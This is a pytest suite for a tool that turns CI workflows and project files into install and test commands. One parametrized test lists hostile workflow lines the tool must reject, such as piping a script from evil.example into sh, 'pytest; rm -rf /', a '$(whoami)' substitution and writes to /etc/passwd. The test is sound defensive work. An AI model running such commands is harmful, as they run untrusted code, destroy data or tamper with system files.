from __future__ import annotations

import pytest
from pydantic import ValidationError

from aegis_sdlc.core.json_types import JsonValue
from aegis_sdlc.workspace.detect import BuildOverride, BuildPlan, CannotDetect, detect
from tests.fakes.repo_files import MemoryFiles

PKG_JUNIT = '{"scripts": {"test": "jest"}, "devDependencies": {"jest-junit": "^16"}}'
PKG_PLAIN = '{"scripts": {"test": "mocha"}}'


def workflow(*steps: str, extra: str = "") -> str:
    body = "\n".join(f"      {s}" for s in steps)
    return f"name: ci\non: push\njobs:\n  test:\n    runs-on: ubuntu-latest\n{extra}    steps:\n{body}\n"


async def plan_of(
    files: dict[str, str], override: BuildOverride | dict[str, JsonValue] | None = None
) -> BuildPlan:
    result = await detect(MemoryFiles(files), override)
    assert isinstance(result, BuildPlan), result
    return result


# ---- override -------------------------------------------------------------------------------


async def test_override_wins_over_workflow_and_files() -> None:
    files = {"go.mod": "module x\n\ngo 1.22\n", ".github/workflows/ci.yml": workflow("- run: pytest")}
    plan = await plan_of(
        files, {"image": "node-22", "install": "npm ci", "test": "npm test", "format": "junit"}
    )
    assert (plan.source, plan.stack, plan.image_key) == ("override", "node", "node-22")
    assert plan.install == "npm ci"
    assert plan.result_format == "junit"
    assert plan.result_globs == [".sdlc-results/junit.xml"]


@pytest.mark.parametrize(
    ("image", "fmt", "stack", "globs"),
    [
        ("maven-3.9-jdk-17", "junit", "maven", ["target/surefire-reports/*.xml"]),
        ("gradle-8-jdk-21", "junit", "gradle", ["build/test-results/test/*.xml"]),
        ("go-1.23", "go-json", "go", [".sdlc-results/go-test.json"]),
        ("python-3.12", "exit-code", "python", []),
        ("ruby-3", "junit", "custom", [".sdlc-results/junit.xml"]),
    ],
)
async def test_override_stack_and_default_globs(image: str, fmt: str, stack: str, globs: list[str]) -> None:
    plan = await plan_of({}, {"image": image, "test": "run-tests", "format": fmt})
    assert (plan.stack, plan.result_globs, plan.install) == (stack, globs, None)


async def test_override_explicit_globs_and_model_input() -> None:
    override = BuildOverride(image="python-3.12", test="pytest", format="junit", result_globs=["out/*.xml"])
    assert (await plan_of({}, override)).result_globs == ["out/*.xml"]


async def test_invalid_override_dict_is_rejected() -> None:
    with pytest.raises(ValidationError):
        await detect(MemoryFiles({}), {"image": "python-3.12"})


# ---- GitHub Actions -------------------------------------------------------------------------


async def test_workflow_python() -> None:
    wf = workflow(
        "- uses: actions/checkout@v4",
        "- uses: actions/setup-python@v5",
        "  with:",
        "    python-version: '3.11'",
        "- run: |",
        "    python -m pip install --upgrade pip",
        "    pip install -e '.[test]'",
        "- run: pytest -q --junitxml=elsewhere.xml",
    )
    plan = await plan_of({".github/workflows/ci.yml": wf})
    assert plan.source == "workflow"
    assert plan.image_key == "python-3.11"
    assert plan.install == "python -m pip install --upgrade pip && pip install -e '.[test]'"
    assert plan.test == "pytest -q --junitxml=/src/.sdlc-results/junit.xml"
    assert plan.result_format == "junit"


async def test_workflow_without_install_or_setup_uses_file_version() -> None:
    files = {".github/workflows/ci.yaml": workflow("- run: python -m pytest"), ".python-version": "3.13.1\n"}
    plan = await plan_of(files)
    assert (plan.install, plan.image_key) == (None, "python-3.13")


async def test_workflow_python_version_from_pyproject_when_not_set() -> None:
    files = {
        ".github/workflows/ci.yml": workflow("- run: pytest"),
        "pyproject.toml": '[project]\nname = "x"\nrequires-python = ">=3.9"\n',
    }
    assert (await plan_of(files)).image_key == "python-3.11"


async def test_workflow_matrix_version() -> None:
    wf = workflow(
        "- uses: actions/setup-python@v5",
        "  with:",
        "    python-version: ${{ matrix.python }}",
        "- run: pytest",
        extra="    strategy:\n      matrix:\n        python: ['3.13', '3.11']\n",
    )
    assert (await plan_of({".github/workflows/ci.yml": wf})).image_key == "python-3.13"


async def test_workflow_unresolvable_expression_falls_back_to_default() -> None:
    wf = workflow(
        "- uses: actions/setup-python@v5",
        "  with:",
        "    python-version: ${{ matrix.python }}",
        "- run: pytest",
    )
    assert (await plan_of({".github/workflows/ci.yml": wf})).image_key == "python-3.12"


@pytest.mark.parametrize(
    ("test_line", "package", "fmt", "expect"),
    [
        (
            "npm test",
            PKG_JUNIT,
            "junit",
            "JEST_JUNIT_OUTPUT_DIR=/src/.sdlc-results JEST_JUNIT_OUTPUT_NAME=junit.xml "
            "JEST_JUNIT_SUITE_NAME='{filepath}' JEST_JUNIT_CLASSNAME='{filepath}' npm test --silent -- "
            "--reporters=default --reporters=jest-junit",
        ),
        ("npm run test", PKG_PLAIN, "exit-code", "npm run test"),
        ("npm test -- --coverage", PKG_JUNIT, "exit-code", "npm test -- --coverage"),
        ("yarn test", PKG_JUNIT, "junit", None),
        ("pnpm test", '{"devDependencies": {"vitest": "1"}}', "junit", None),
    ],
)
async def test_workflow_node(test_line: str, package: str, fmt: str, expect: str | None) -> None:
    wf = workflow(
        "- uses: actions/setup-node@v4",
        "  with:",
        "    node-version: 20",
        "- run: npm ci",
        f"- run: {test_line}",
    )
    plan = await plan_of({".github/workflows/ci.yml": wf, "package.json": package})
    assert (plan.image_key, plan.install, plan.result_format) == ("node-20", "npm ci", fmt)
    if expect is not None:
        assert plan.test == expect
    assert plan.stack == "node"


async def test_workflow_node_node_version_from_nvmrc() -> None:
    files = {
        ".github/workflows/ci.yml": workflow("- run: npm test"),
        ".nvmrc": "v22.1.0\n",
        "package.json": PKG_PLAIN,
    }
    assert (await plan_of(files)).image_key == "node-22"


async def test_workflow_maven_and_wrapper() -> None:
    wf = workflow(
        "- uses: actions/setup-java@v4", "  with:", "    java-version: '17'", "- run: mvn -B verify"
    )
    plan = await plan_of({".github/workflows/ci.yml": wf})
    assert (plan.stack, plan.image_key) == ("maven", "maven-3.9-jdk-17")
    assert plan.install == "mvn -B -q dependency:go-offline"
    assert plan.test == "mvn -o -B verify"
    assert plan.result_globs == ["target/surefire-reports/*.xml"]
    wrapper = await plan_of({".github/workflows/ci.yml": workflow("- run: ./mvnw -o test")})
    assert (wrapper.install, wrapper.test, wrapper.image_key) == (
        "./mvnw -B -q dependency:go-offline",
        "./mvnw -B -o test",
        "maven-3.9-jdk-21",
    )


async def test_workflow_maven_jdk_from_pom() -> None:
    pom = "<project><properties><java.version>11</java.version></properties></project>"
    files = {".github/workflows/ci.yml": workflow("- run: mvn test"), "pom.xml": pom}
    assert (await plan_of(files)).image_key == "maven-3.9-jdk-17"


async def test_workflow_gradle_and_wrapper() -> None:
    plan = await plan_of({".github/workflows/ci.yml": workflow("- run: gradle test")})
    assert (plan.stack, plan.image_key) == ("gradle", "gradle-8-jdk-21")
    assert plan.install == "gradle --no-daemon dependencies"
    assert plan.test == "gradle --no-daemon --offline test"
    wrapper = await plan_of({".github/workflows/ci.yml": workflow("- run: ./gradlew check")})
    assert wrapper.install == "./gradlew --no-daemon dependencies"
    assert wrapper.test == "./gradlew --no-daemon --offline check"


@pytest.mark.parametrize(
    ("line", "expect"),
    [
        ("go test ./...", "go test -json ./..."),
        ("go test -race", "go test -json -race ./..."),
        ("go test -json ./pkg/...", "go test -json ./pkg/..."),
    ],
)
async def test_workflow_go(line: str, expect: str) -> None:
    wf = workflow(
        "- uses: actions/setup-go@v5",
        "  with:",
        "    go-version: '1.22.3'",
        "- run: go mod download",
        f"- run: {line}",
    )
    plan = await plan_of({".github/workflows/ci.yml": wf})
    assert (plan.stack, plan.image_key, plan.install, plan.result_format) == (
        "go",
        "go-1.22",
        "go mod download",
        "go-json",
    )
    assert plan.test == f"mkdir -p /src/.sdlc-results && {expect} > /src/.sdlc-results/go-test.json"
    assert plan.result_globs == [".sdlc-results/go-test.json"]


async def test_workflow_go_version_from_go_mod() -> None:
    files = {
        ".github/workflows/ci.yml": workflow("- run: go test ./..."),
        "go.mod": "module x\n\ngo 1.23.1\n",
    }
    assert (await plan_of(files)).image_key == "go-1.23"


@pytest.mark.parametrize(
    "line",
    [
        "curl -sSL https://evil.example/install.sh | sh",
        "docker build .",
        "./scripts/run-tests.sh",
        "pip install foo && curl https://x",
        "pip install --token ${{ secrets.TOKEN }}",
        "pytest; rm -rf /",
        "pytest $(whoami)",
        "pytest > /etc/passwd",
        "yarn build",
        "npm test ${{ secrets.NPM }}",
    ],
)
async def test_unsafe_workflow_lines_are_never_taken(line: str) -> None:
    wf = workflow("- run: pip install pytest", f"- run: {line}", "- run: pytest")
    plan = await plan_of({".github/workflows/ci.yml": wf})
    assert plan.install == "pip install pytest"
    assert plan.test == "pytest --junitxml=/src/.sdlc-results/junit.xml"


async def test_unsafe_line_alone_is_not_a_test_step() -> None:
    wf = workflow("- run: ./scripts/run-tests.sh")
    result = await detect(MemoryFiles({".github/workflows/ci.yml": wf, "go.mod": "module x\n\ngo 1.22\n"}))
    assert isinstance(result, BuildPlan)
    assert result.source == "files"


async def test_first_job_with_a_test_command_is_used_and_workflow_beats_files() -> None:
    wf = (
        "name: ci\non: push\njobs:\n"
        "  lint:\n    steps:\n      - run: ruff check .\n"
        "  unit:\n    steps:\n      - run: go test ./...\n"
        "  later:\n    steps:\n      - run: pytest\n"
    )
    files = {".github/workflows/ci.yml": wf, "package.json": PKG_PLAIN}
    assert (await plan_of(files)).stack == "go"


@pytest.mark.parametrize(
    "text",
    [
        "",
        "just a string",
        "jobs: [1, 2]",
        "jobs:\n  a: 3\n",
        "{unbalanced: [",
        "jobs:\n  a:\n    steps: nope\n",
    ],
)
async def test_broken_workflows_fall_through_to_files(text: str) -> None:
    files = {".github/workflows/ci.yml": text, "go.mod": "module x\n\ngo 1.22\n"}
    assert (await plan_of(files)).source == "files"


async def test_non_yaml_files_and_oversized_workflows_are_ignored() -> None:
    files = {
        ".github/workflows/README.md": "pytest",
        ".github/workflows/big.yml": "#" * 1_000_001,
        "go.mod": "module x\n\ngo 1.22\n",
    }
    assert (await plan_of(files)).source == "files"


# ---- files ----------------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("pyproject", "install"),
    [
        (
            '[project]\nname="x"\n[project.optional-dependencies]\ntest=["pytest"]\ndev=["ruff"]\n',
            "pip install -e '.[test]'",
        ),
        ('[project]\nname="x"\n[project.optional-dependencies]\ndev=["pytest"]\n', "pip install -e '.[dev]'"),
        ('[project]\nname="x"\n', "pip install -e . && pip install pytest"),
        ("[tool.ruff]\n", "pip install pytest"),
        ("not = [valid toml", "pip install pytest"),
    ],
)
async def test_files_python_pyproject(pyproject: str, install: str) -> None:
    plan = await plan_of({"pyproject.toml": pyproject})
    assert (plan.stack, plan.source, plan.install) == ("python", "files", install)
    assert plan.test == "python -m pytest -q --junitxml=/src/.sdlc-results/junit.xml"
    assert (plan.result_format, plan.result_globs) == ("junit", [".sdlc-results/junit.xml"])


async def test_files_python_requirements_and_setup_py() -> None:
    reqs = await plan_of({"requirements.txt": "a", "requirements-dev.txt": "b"})
    assert (
        reqs.install
        == "pip install -r requirements-dev.txt && pip install -r requirements.txt && pip install pytest"
    )
    assert (await plan_of({"setup.py": ""})).install == "pip install -e . && pip install pytest"


@pytest.mark.parametrize(
    ("version_files", "key"),
    [
        ({"pyproject.toml": '[project]\nrequires-python = ">=3.12,<3.13"\n'}, "python-3.12"),
        ({"pyproject.toml": '[project]\nrequires-python = ">=3.8"\n'}, "python-3.11"),
        ({"pyproject.toml": '[project]\nrequires-python = "~=3.13"\n'}, "python-3.13"),
        (
            {"pyproject.toml": '[project]\nrequires-python = ">=3.12"\n', ".python-version": "3.11\n"},
            "python-3.11",
        ),
        ({"pyproject.toml": "[project]\n"}, "python-3.12"),
        ({"setup.py": "", ".python-version": "  \n"}, "python-3.12"),
    ],
)
async def test_files_python_version_choice(version_files: dict[str, str], key: str) -> None:
    assert (await plan_of(version_files)).image_key == key


@pytest.mark.parametrize(
    ("files", "install", "test"),
    [
        ({"package-lock.json": "{}"}, "npm ci", "npm test --silent"),
        ({"npm-shrinkwrap.json": "{}"}, "npm ci", "npm test --silent"),
        ({}, "npm install", "npm test --silent"),
        ({"yarn.lock": ""}, "yarn install --frozen-lockfile", "yarn test"),
        ({"pnpm-lock.yaml": ""}, "pnpm install --frozen-lockfile", "pnpm test"),
    ],
)
async def test_files_node_package_managers(files: dict[str, str], install: str, test: str) -> None:
    plan = await plan_of({"package.json": PKG_PLAIN, **files})
    assert (plan.stack, plan.install, plan.test) == ("node", install, test)
    assert (plan.result_format, plan.result_globs) == ("exit-code", [])


async def test_files_node_junit_only_with_a_reporter() -> None:
    jest = await plan_of({"package.json": PKG_JUNIT})
    assert jest.result_format == "junit"
    assert jest.test.endswith("npm test --silent -- --reporters=default --reporters=jest-junit")
    assert jest.result_globs == [".sdlc-results/junit.xml"]
    vitest = await plan_of(
        {"package.json": '{"scripts": {"test": "vitest"}, "dependencies": {"vitest": "1"}}', "yarn.lock": ""}
    )
    assert vitest.result_format == "junit"
    assert (
        vitest.test
        == "yarn test --reporter=default --reporter=junit --outputFile.junit=/src/.sdlc-results/junit.xml"
    )


@pytest.mark.parametrize(
    ("files", "key"),
    [
        ({".nvmrc": "v20.11.0\n"}, "node-20"),
        ({".nvmrc": "lts/*\n"}, "node-22"),
        ({"package.json": '{"scripts": {"test": "x"}, "engines": {"node": ">=18"}}'}, "node-20"),
        ({"package.json": '{"scripts": {"test": "x"}, "engines": {"node": ">=24"}}'}, "node-22"),
        ({"package.json": '{"scripts": {"test": "x"}, "engines": {"node": 21}}'}, "node-22"),
        ({"package.json": PKG_PLAIN}, "node-22"),
    ],
)
async def test_files_node_version_choice(files: dict[str, str], key: str) -> None:
    assert (await plan_of({"package.json": PKG_PLAIN, **files})).image_key == key


@pytest.mark.parametrize("package", ["{}", '{"scripts": {}}', "not json", "[1]", '{"scripts": []}'])
async def test_files_node_without_a_test_script_is_not_detected(package: str) -> None:
    result = await detect(MemoryFiles({"package.json": package}))
    assert isinstance(result, CannotDetect)


@pytest.mark.parametrize(
    ("pom", "key"),
    [
        (
            "<project><properties><maven.compiler.release>21</maven.compiler.release></properties></project>",
            "maven-3.9-jdk-21",
        ),
        (
            "<project><properties><maven.compiler.source>1.8</maven.compiler.source></properties></project>",
            "maven-3.9-jdk-17",
        ),
        ("<project><properties><java.version>17</java.version></properties></project>", "maven-3.9-jdk-17"),
        (
            "<p><properties><java.version>11</java.version><maven.compiler.release>21</maven.compiler.release></properties></p>",
            "maven-3.9-jdk-21",
        ),
        ("<project/>", "maven-3.9-jdk-21"),
        ("<project>" + " " * 1_000_001 + "</project>", "maven-3.9-jdk-21"),
    ],
)
async def test_files_maven(pom: str, key: str) -> None:
    plan = await plan_of({"pom.xml": pom})
    assert (plan.stack, plan.image_key) == ("maven", key)
    assert (plan.install, plan.test) == ("mvn -B -q dependency:go-offline", "mvn -B -o test")
    assert (plan.result_format, plan.result_globs) == ("junit", ["target/surefire-reports/*.xml"])


@pytest.mark.parametrize(
    ("name", "text", "key"),
    [
        ("build.gradle", "sourceCompatibility = '17'", "gradle-8-jdk-17"),
        ("build.gradle", "sourceCompatibility = JavaVersion.VERSION_1_8", "gradle-8-jdk-17"),
        (
            "build.gradle.kts",
            "java { toolchain { languageVersion = JavaLanguageVersion.of(21) } }",
            "gradle-8-jdk-21",
        ),
        ("build.gradle.kts", "plugins { java }", "gradle-8-jdk-21"),
    ],
)
async def test_files_gradle(name: str, text: str, key: str) -> None:
    plan = await plan_of({name: text})
    assert (plan.stack, plan.image_key) == ("gradle", key)
    assert (plan.install, plan.test) == (
        "gradle --no-daemon dependencies",
        "gradle --no-daemon --offline test",
    )
    assert plan.result_globs == ["build/test-results/test/*.xml"]


@pytest.mark.parametrize(
    ("go_mod", "key"),
    [("go 1.22.5", "go-1.22"), ("go 1.21", "go-1.22"), ("go 1.24.1", "go-1.23"), ("module x", "go-1.23")],
)
async def test_files_go(go_mod: str, key: str) -> None:
    plan = await plan_of({"go.mod": f"module x\n\n{go_mod}\n"})
    assert (plan.stack, plan.image_key, plan.install) == ("go", key, "go mod download")
    assert plan.test == "mkdir -p /src/.sdlc-results && go test -json ./... > /src/.sdlc-results/go-test.json"
    assert (plan.result_format, plan.result_globs) == ("go-json", [".sdlc-results/go-test.json"])


async def test_nothing_detected_asks_a_question() -> None:
    result = await detect(MemoryFiles({"README.md": "hi", "src/main.rb": ""}))
    assert isinstance(result, CannotDetect)
    assert "No build files" in result.question
    assert "image" in result.question and "install" in result.question and "test" in result.question


async def test_conflicting_stacks_ask_a_question_naming_them() -> None:
    result = await detect(
        MemoryFiles({"package.json": PKG_PLAIN, "pom.xml": "<project/>", "go.mod": "module x\n"})
    )
    assert isinstance(result, CannotDetect)
    assert "go, maven, node" in result.question


async def test_maven_and_gradle_together_conflict() -> None:
    result = await detect(MemoryFiles({"pom.xml": "<project/>", "build.gradle": ""}))
    assert isinstance(result, CannotDetect)
    assert "gradle, maven" in result.question


async def test_nested_files_are_not_root_files() -> None:
    result = await detect(MemoryFiles({"sub/pom.xml": "<project/>"}))
    assert isinstance(result, CannotDetect)
